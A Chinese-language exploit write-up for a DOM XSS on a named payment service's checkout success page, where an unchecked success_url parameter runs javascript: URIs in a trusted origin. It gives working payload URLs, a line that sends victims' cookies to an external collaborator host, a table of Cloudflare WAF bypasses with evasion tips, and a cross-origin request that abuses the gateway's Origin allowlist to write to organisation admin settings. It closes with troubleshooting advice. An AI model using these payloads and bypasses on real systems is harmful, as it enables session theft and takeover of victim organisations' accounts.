# INFINI 收银台 /success：success_url 未校验 scheme → javascript: URI 同源执行

## 0. 结论
`https://checkout.infini.money/success` 的 `success_url` 参数被原样赋给按钮「Return to Merchant」的
`window.location.href`，没有 scheme 白名单、没有同源校验。页面本身无 CSP，因此
`success_url=javascript:...` 会在 **checkout.infini.money 源内**执行攻击者 JS（DOM XSS）。

该源同时被 `gateway.infini.money` 的 `/portal/organization/*` 视为可信 Origin
（白名单按 host 后缀 `.infini.money` 匹配，CORS 回显 `Access-Control-Allow-Origin` +
`Access-Control-Allow-Credentials: true`），所以这是一个「可信源上的 JS 执行载体」，
可用于对受害者组织后台发起跨站读写。

## 1. 前置条件
- 任意一个可渲染的已支付订单：`order_id` + `token`（payment service JWT）。
  可自助获取：
  ```
  POST https://gateway.infini.money/developer/api/v1/demo/cashier-order
  → {"order_id":"<ORDER_UUID>", "token":"<JWT>", ...}
  ```
- 受害者（组织 Admin）浏览器需要点击页面上的「Return to Merchant」按钮。
- 目标页面无 CSP（实测响应头无 Content-Security-Policy）。

## 2. 基线：确认 success_url 是真实导航 sink
```
GET /success?order_id=<ORDER_UUID>&token=<JWT>&success_url=https%3A%2F%2Fexample.org%2Fok
```
页面返回 `Successfully paid … / Return to Merchant`。
用 Playwright 打开并 click「Return to Merchant」：
- after_url = https://example.org/ok
- title = Example Domain
→ success_url 直接进入客户端导航，不存在中间白名单跳板。

## 3. 武器化：javascript: URI
```
GET /success?order_id=<ORDER_UUID>&token=<JWT>&success_url=javascript%3Aself.name%3D%27zz9k2%27%3B0
```
Playwright 打开 → 点击按钮 → `page.evaluate(() => window.name)`：
- window.name = `zz9k2`
- location.origin = `https://checkout.infini.money`
- after_url 仍为 success 页（未离开）
→ 攻击者 JS 在同源上下文真实执行。

实际利用时把赋值换成外带，例如：
```js
javascript:(new Image).src='https://<collab>/x?d='+encodeURIComponent(document.cookie);0
```

## 4. Cloudflare WAF 行为（实测矩阵）
| 载荷形态 | 结果 |
|---|---|
| `javascript:self.name='zz9k2';0` | 200（应用页 __next_f） |
| `java%09script:...`（tab） | 200 |
| `%00javascript:...`（NUL） | 200 |
| `JaVaScRiPt:...`（大小写） | 200 |
| `javascript:self['na'+'me']=...`（分片） | 200 |
| `javascript:void(...)` | 403 CFBLOCK |
| `javascript:eval(atob(...))` | 403 CFBLOCK |
| `javascript:top.location=...` | 403 CFBLOCK |
| 含 `fetch(` 的完整 CSRF 载荷 | 403 CFBLOCK |

要点：WAF 是关键字匹配，不是语义解析。避免 `fetch(` / `XMLHttpRequest` / `void(` /
`eval(` / `atob(` / `top.location`，改用 `<img>`、`<script src>` 外带或字符串分片。

## 5. 借用该源打 gateway 的 Origin 白名单
```
POST https://gateway.infini.money/portal/organization/invitations HTTP/2
Cookie: access_token=<VICTIM_ORG_ADMIN_JWT>
Content-Type: text/plain
Origin: https://checkout.infini.money

{"name":"x","email":"<attacker@example>","role_ids":["<ROLE_UUID>"]}
```
- 返回 `HTTP 200 {"code":90006,"message":"Pending invitation already exists"}`
  （该 email 此前由正常 JSON 请求创建，说明请求已进入业务层）
- 对照：`Origin: https://evil.example` → `403 Forbidden`
→ checkout 源在 Origin 白名单内，可跨站写组织后台。

## 6. 失败时的常见原因
1. 页面没点按钮 —— sink 只挂在 onClick 上，不是自动跳转。
2. order/token 过期或不匹配 —— 页面不渲染「Successfully paid」，按钮不存在。
3. 载荷命中 WAF 关键字 —— 见第 4 节，换写法或用外带通道。
4. 手工粘贴 `javascript:` 到地址栏 —— 浏览器会剥离 scheme，必须让它从 URL 参数
   （`success_url=`）进入 `location.href`。
5. 误判同源：payload 执行后 `location.origin` 必须是 checkout 源，否则不是本条。

## 7. 已知边界（如实记录）
邀请端点的端到端「自动入组」本轮未完成：完整 CSRF 载荷含 `fetch(` 被 CF WAF 403 挡住。
这是 WAF 层阻挡，不是 sink 不可用——换外带/表单提交方式仍可尝试。
